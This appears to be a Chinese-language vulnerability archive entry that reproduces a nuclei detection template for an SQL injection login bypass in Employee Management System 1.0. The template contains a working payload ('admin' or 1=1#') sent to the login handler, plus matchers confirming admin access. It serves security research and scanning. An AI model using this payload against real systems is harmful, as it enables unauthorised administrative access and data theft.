---
title: 'ems-sqli: Employee Management System 1.0 - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Employee Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ems-sqli.yaml
biupoc_url: https://poc.biu.life/ti/xzFZe2jaFrJJmX1XSsgddd8capxec49vuVzS_j5PsiqdcTQBFmXWGDrf2e3gWY1YcUAD8s4rn_5JChCu3bR6rOChPp968KGm7JzuVvQbCrc
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ems-sqli.yaml
- https://www.exploit-db.com/exploits/51911
- https://github.com/BurakSevben/CVEs/blob/main/Employee%20Management%20System/Employee%20Managment%20System%20-%20SQL%20Injection%20-%201.md
- https://www.exploit-db.com/exploits/51950
- https://cxsecurity.com/issue/WLB-2024020062
- https://www.exploit-db.com/exploits/51803
---

# ems-sqli: Employee Management System 1.0 - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xzFZe2jaFrJJmX1XSsgddd8capxec49vuVzS_j5PsiqdcTQBFmXWGDrf2e3gWY1YcUAD8s4rn_5JChCu3bR6rOChPp968KGm7JzuVvQbCrc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Employee Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Employee Management System 1.0 contains a SQL injection vulnerability via the username parameter. An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.

## PoC

```yaml
id: ems-sqli

info:
  name: Employee Management System 1.0 - SQL Injection
  author: arafatansari
  severity: critical
  description: |
    Employee Management System 1.0 contains a SQL injection vulnerability via the username parameter.  An attacker can possibly obtain sensitive information from a database, modify data, and execute unauthorized administrative operations in the context of the affected site.
  reference:
    - https://www.exploit-db.com/exploits/48882
    - https://www.sourcecodester.com/sites/default/files/download/razormist/employee-management-system.zip
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
  tags: ems,sqli,cms,auth-bypass,edb,vuln

http:
  - raw:
      - |
        POST /process/aprocess.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        mailuid=admin' or 1=1#&pwd={{rand_base(5)}}&login-submit=Login

    host-redirects: true
    max-redirects: 2

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Admin Panel'
          - 'Log Out'
          - 'Employee Management System'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022047dc762b4f5f94d9d01dc896995eee5fb8aa870b201ab2af05ff317def712d59022100dc55f465ff61f41edfb3424ce8601aa6a62814a6713a1f2e8f925cad35cd1240:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ems-sqli-employee-management-system-1-0-sql-injection.yaml`](../../pocs/2025/2025_ems-sqli-employee-management-system-1-0-sql-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ems-sqli.yaml
- https://www.exploit-db.com/exploits/51911
- https://github.com/BurakSevben/CVEs/blob/main/Employee%20Management%20System/Employee%20Managment%20System%20-%20SQL%20Injection%20-%201.md
- https://www.exploit-db.com/exploits/51950
- https://cxsecurity.com/issue/WLB-2024020062
- https://www.exploit-db.com/exploits/51803
